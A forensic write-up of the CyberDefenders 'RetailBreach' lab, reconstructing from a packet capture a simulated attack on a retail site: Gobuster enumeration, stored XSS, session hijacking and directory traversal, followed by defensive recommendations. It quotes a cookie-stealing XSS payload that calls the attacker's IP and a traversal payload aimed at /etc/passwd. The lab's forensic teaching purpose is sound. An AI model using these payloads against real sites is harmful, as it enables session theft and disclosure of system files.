 <div align="center">

# CyberDefenders – RetailBreach

### Network Forensics | DFIR Investigation

<p>
  <a href="https://cyberdefenders.org/blueteam-ctf-challenges/retailbreach/">
    <img src="https://img.shields.io/badge/CyberDefenders-RetailBreach-blue?style=for-the-badge" alt="CyberDefenders RetailBreach">
  </a>
  <img src="https://img.shields.io/badge/Category-Network%20Forensics-purple?style=for-the-badge" alt="Network Forensics">
  <img src="https://img.shields.io/badge/Tool-Wireshark-blue?style=for-the-badge" alt="Wireshark">
  <img src="https://img.shields.io/badge/Difficulty-Easy-green?style=for-the-badge" alt="Easy">
</p>

**A Network Forensics Investigation of a Simulated Retail Platform Breach**

[Official Lab](https://cyberdefenders.org/blueteam-ctf-challenges/retailbreach/) • [Investigation](#investigation-overview) • [Findings](#investigation-findings)

</div>

---

## Lab Information

| Attribute | Details |
|:---|:---|
| Platform | CyberDefenders |
| Lab Name | RetailBreach |
| Category | Network Forensics |
| Difficulty | Easy |
| Estimated Duration | 45 Minutes |
| Primary Tool Used | Wireshark |
| Evidence Type | Network Packet Capture |
| Capture File | `RetailBreach.pcap` |
| Lab Reference | [CyberDefenders – RetailBreach](https://cyberdefenders.org/blueteam-ctf-challenges/retailbreach/) |

## Investigation Overview

ShopSphere, a prominent online retail platform, experienced unusual administrative login activity during late-night hours. Customer complaints about unexplained account anomalies raised concerns about a potential security breach.

The objective of this investigation was to examine the captured network traffic, identify the attacker's IP address, reconstruct the attack sequence, extract malicious payloads, and identify the web application vulnerabilities exploited during the incident.

The investigation was performed using Wireshark, focusing on HTTP traffic, network endpoints, suspicious requests, and TCP stream analysis.

## Investigation Objectives

- Identify the attacker's IP address.
- Detect directory brute-forcing activity and identify the tool used.
- Extract and analyze the malicious XSS payload.
- Establish the administrator's interaction timeline.
- Identify the stolen PHP session token.
- Determine the exploited web application script.
- Identify the directory traversal payload used to access a sensitive system file.

## 1. Initial PCAP Analysis

The investigation started with an examination of the supplied packet capture to understand the network environment and identify potentially suspicious communication patterns.

### 1.1 PCAP File Properties

The capture file was opened in Wireshark and its metadata was examined.

| Property | Value |
|:---|:---|
| Filename | `RetailBreach.pcap` |
| File Size | 4,111 KB |
| Total Packets | 14,696 |
| Capture Duration | 40 minutes, 53 seconds |
| First Packet | 2024-03-29 11:50:11 |
| Last Packet | 2024-03-29 12:31:05 |
| Encapsulation | Ethernet |

<p align="center">
  <img src="evidence/SS-01-pcap-properties.png" alt="PCAP File Properties" width="850">
  <br>
  <em>Figure 01 – RetailBreach PCAP capture properties in Wireshark.</em>
</p>

### 1.2 Protocol Hierarchy

The Protocol Hierarchy statistics were examined to determine the distribution of protocols in the captured traffic.

| Protocol | Packets | Percentage |
|:---|---:|---:|
| TCP | 14,696 | 100% |
| HTTP | 9,334 | 63.5% |
| SSH | 2,404 | 16.4% |
| Line-based text data | 4,661 | 31.7% |

HTTP represented a significant portion of the captured traffic, making it the primary focus of the investigation.

<p align="center">
  <img src="evidence/SS-02-protocol-hierarchy.png" alt="Protocol Hierarchy" width="850">
  <br>
  <em>Figure 02 – Protocol hierarchy analysis.</em>
</p>

### 1.3 HTTP Statistics

HTTP statistics revealed a substantial number of unsuccessful requests.

| HTTP Activity | Count |
|:---|---:|
| Total HTTP Packets | 9,334 |
| GET Requests | 4,664 |
| POST Requests | 3 |
| HTTP 404 Responses | 4,608 |
| HTTP 403 Responses | 4 |
| HTTP 200 Responses | 47 |

The large number of HTTP 404 responses suggested possible directory enumeration activity and warranted further investigation.

<p align="center">
  <img src="evidence/SS-03-http-statistics.png" alt="HTTP Statistics" width="850">
  <br>
  <em>Figure 03 – HTTP request and response statistics.</em>
</p>

## 2. Network Endpoint Analysis

The IPv4 Endpoints statistics were examined to identify the primary communicating systems.

Three major IP addresses were identified:

| IP Address | Packets | Identified Role |
|:---|---:|:---|
| `73.124.17.52` | 14,696 | Web Server |
| `111.224.180.128` | 14,517 | Attacker |
| `135.143.142.5` | 179 | Administrator |

The IP address `111.224.180.128` generated suspicious requests targeting administrative resources and application endpoints.

The IP address `135.143.142.5` was identified as the administrator's system through its website navigation and subsequent interaction with the affected reviews page.

<p align="center">
  <img src="evidence/SS-04-ipv4-endpoints.png" alt="IPv4 Endpoints" width="850">
  <br>
  <em>Figure 04 – IPv4 endpoint statistics showing the three primary systems.</em>
</p>

### 2.1 Administrator Traffic Analysis

The administrator's HTTP requests were isolated to understand website navigation and identify interactions with administrative pages.

**Wireshark display filter:**

```wireshark
ip.src == 135.143.142.5 && http.request
```

The traffic included requests to resources such as:

- `/`
- `/about.php`
- `/reviews.php`
- `/products.php`
- `/login.php`
- `/admin/dashboard.php`

<p align="center">
  <img src="evidence/SS-05-admin-traffic.png" alt="Administrator HTTP Traffic" width="850">
  <br>
  <em>Figure 05 – HTTP requests originating from the administrator's IP address.</em>
</p>

### 2.2 Attacker Traffic Analysis

The attacker's HTTP requests were isolated using the following display filter:

```wireshark
ip.src == 111.224.180.128 && http.request
```

The investigation revealed requests targeting several application resources, including:

- `/admin/`
- `/admin/dashboard.php`
- `/admin/review_manager.php`
- `/admin/log_viewer.php`

The repeated requests and access attempts indicated suspicious reconnaissance and administrative resource discovery.

<p align="center">
  <img src="evidence/SS-06-attacker-traffic.png" alt="Attacker HTTP Traffic" width="850">
  <br>
  <em>Figure 06 – Suspicious HTTP requests originating from the attacker.</em>
</p>

## 3. Directory Enumeration – Gobuster

The attacker performed directory brute-forcing to discover hidden paths and application resources.

The HTTP stream revealed repeated requests to different directory names, many of which returned HTTP 404 responses.

The HTTP User-Agent header provided direct evidence of the tool used:

```http
User-Agent: gobuster/3.6
```

The traffic confirmed that the attacker used **Gobuster version 3.6**.

The identification was validated by examining the HTTP stream containing directory enumeration requests.

<p align="center">
  <img src="evidence/SS-07-gobuster-identification.png" alt="Gobuster User Agent Evidence" width="850">
  <br>
  <em>Figure 07 – HTTP stream revealing the Gobuster 3.6 User-Agent.</em>
</p>

## 4. Cross-Site Scripting (XSS) Investigation

Further investigation revealed a malicious POST request targeting the customer reviews functionality.

### 4.1 Identifying the Injection Point

The suspicious request was directed towards:

```http
POST /reviews.php HTTP/1.1
```

The attacker submitted a malicious JavaScript payload through the `review` parameter.

The submitted parameter was URL-encoded within the HTTP request.

### 4.2 Recovered XSS Payload

After decoding the submitted parameter, the following JavaScript payload was identified:

```javascript
<script>fetch('http://111.224.180.128/' + document.cookie);</script>
```

### 4.3 Payload Analysis

The malicious JavaScript performs the following operations:

1. Executes JavaScript in the browser context.
2. Accesses browser cookies through `document.cookie`.
3. Uses the Fetch API to send cookie information to the attacker's IP address.
4. Potentially exposes the administrator's session information to the attacker.

The malicious review was subsequently displayed on the reviews page, indicating a stored XSS vulnerability.

<p align="center">
  <img src="evidence/SS-08-xss-injection.png" alt="XSS Injection Evidence" width="850">
  <br>
  <em>Figure 08 – Recovered XSS payload within the HTTP POST request and response stream.</em>
</p>

## 5. Administrator Interaction and Session Hijacking

After identifying the XSS payload, the investigation focused on determining when the administrator accessed the affected page.

### 5.1 Administrator's First Relevant Visit

The following Wireshark display filter was used:

```wireshark
ip.src == 135.143.142.5 && http.request.uri == "/reviews.php"
```

Two requests were identified.

The first request occurred before the malicious review submission. The subsequent request was identified as the relevant administrator visit after the injection.

The packet details established the following timestamp:

**29 March 2024 – 12:09:50.869880 UTC**

<p align="center">
  <img src="evidence/SS-09-admin-page-visit.png" alt="Administrator Reviews Page Visit" width="850">
  <br>
  <em>Figure 09 – Administrator's request to the affected reviews page and packet timestamp.</em>
</p>

### 5.2 Session Token Investigation

The injected JavaScript was designed to transmit browser cookies to the attacker's IP address.

Traffic involving the attacker's IP was examined using:

```wireshark
ip.addr == 111.224.180.128
```

Further inspection of HTTP requests and TCP streams revealed the session cookie used in subsequent requests made by the attacker.

The recovered session identifier was treated as sensitive authentication evidence and is redacted from this public report.

The attacker subsequently made requests to the web server using the recovered PHP session cookie, indicating session reuse.

<p align="center">
  <img src="evidence/SS-10-session-hijacking.png" alt="Session Hijacking Evidence" width="850">
  <br>
  <em>Figure 10 – HTTP request evidence showing PHP session cookie reuse. Sensitive values are redacted.</em>
</p>

## 6. Directory Traversal Investigation

Further investigation revealed suspicious requests targeting the application's administrative log viewer.

The following HTTP request was identified:

```http
GET /admin/log_viewer.php?file=../../../../etc/passwd HTTP/1.1
```

### 6.1 Payload Analysis

The attacker supplied the following path traversal payload:

```text
../../../../etc/passwd
```

The payload attempts to navigate outside the intended application directory and access the Linux system's `/etc/passwd` file.

The targeted application functionality was:

```text
/admin/log_viewer.php
```

This activity indicates an attempted directory traversal attack.

The captured request establishes the access attempt, but does not independently prove that the sensitive file was successfully retrieved.

<p align="center">
  <img src="evidence/SS-11-directory-traversal.png" alt="Directory Traversal Evidence" width="850">
  <br>
  <em>Figure 11 – HTTP request targeting /etc/passwd through the administrative log viewer.</em>
</p>

## 7. Investigation Findings

The investigation established the following findings:

| No. | Investigation Question | Finding |
|:---:|:---|:---|
| 01 | Attacker IP Address | `111.224.180.128` |
| 02 | Directory Brute-Forcing Tool | Gobuster 3.6 |
| 03 | XSS Payload | Fetch-based cookie exfiltration |
| 04 | Administrator's Relevant Page Visit | `2024-03-29 12:09:50.869880 UTC` |
| 05 | Stolen Session Token | PHPSESSID – value redacted |
| 06 | Exploited Script | `log_viewer.php` |
| 07 | Sensitive File Access Payload | `../../../../etc/passwd` |

## 8. Attack Timeline

The following timeline reconstructs the observed attack activity using the captured network traffic.

| Time (UTC) | Activity |
|:---|:---|
| 29 Mar 2024, 12:01:42 | Gobuster directory enumeration observed |
| 29 Mar 2024, 12:08:47 | Malicious review submission and XSS response observed |
| 29 Mar 2024, 12:09:50.869880 | Administrator visits the affected reviews page |
| Subsequent activity | Attacker sends requests using the recovered session |
| Subsequent activity | Directory traversal attempt against `/admin/log_viewer.php` |

<blockquote>
<strong>Timestamp note:</strong> The 12:08:47 GMT value was observed in the HTTP response Date header. It should not be treated as the exact packet arrival timestamp of the malicious POST request.
</blockquote>

## 9. Security Recommendations

The following security improvements are recommended to prevent similar attacks.

### Cross-Site Scripting Prevention

- Implement context-aware output encoding.
- Sanitize and validate user-submitted reviews.
- Deploy a restrictive Content Security Policy (CSP).
- Avoid rendering untrusted HTML directly.

### Session Security

- Set session cookies with `HttpOnly`, `Secure`, and `SameSite` attributes.
- Regenerate session identifiers after authentication.
- Implement session expiration and revocation.
- Monitor unusual session reuse and administrative access.

### Directory Traversal Prevention

- Restrict file access to approved directories.
- Canonicalize and validate file paths.
- Avoid accepting arbitrary file paths from user-controlled parameters.
- Apply least-privilege permissions to application processes.

### Administrative Security

- Enforce multi-factor authentication.
- Restrict administrative access.
- Monitor repeated login attempts and unusual administrative activity.
- Maintain centralized application and access logs.

## 10. Conclusion

The ShopSphere network traffic investigation identified suspicious activity originating from `111.224.180.128`.

The investigation uncovered directory enumeration using Gobuster, a stored XSS payload submitted through the reviews functionality, administrator interaction with the affected page, and subsequent PHP session reuse.

Further analysis revealed an attempted directory traversal attack against the administrative log viewer, targeting the Linux `/etc/passwd` file.

The investigation demonstrates how network traffic analysis can be used to reconstruct web application attack activity, identify compromised authentication mechanisms, and uncover post-exploitation attempts.

---

## References

- [CyberDefenders – RetailBreach Lab](https://cyberdefenders.org/blueteam-ctf-challenges/retailbreach/)
- [Wireshark – Official Website](https://www.wireshark.org/)
- [MITRE ATT&CK](https://attack.mitre.org/)

---

<div align="center">

**Investigation completed using Wireshark**

*Digital Forensics and Incident Response | Network Forensics*

</div>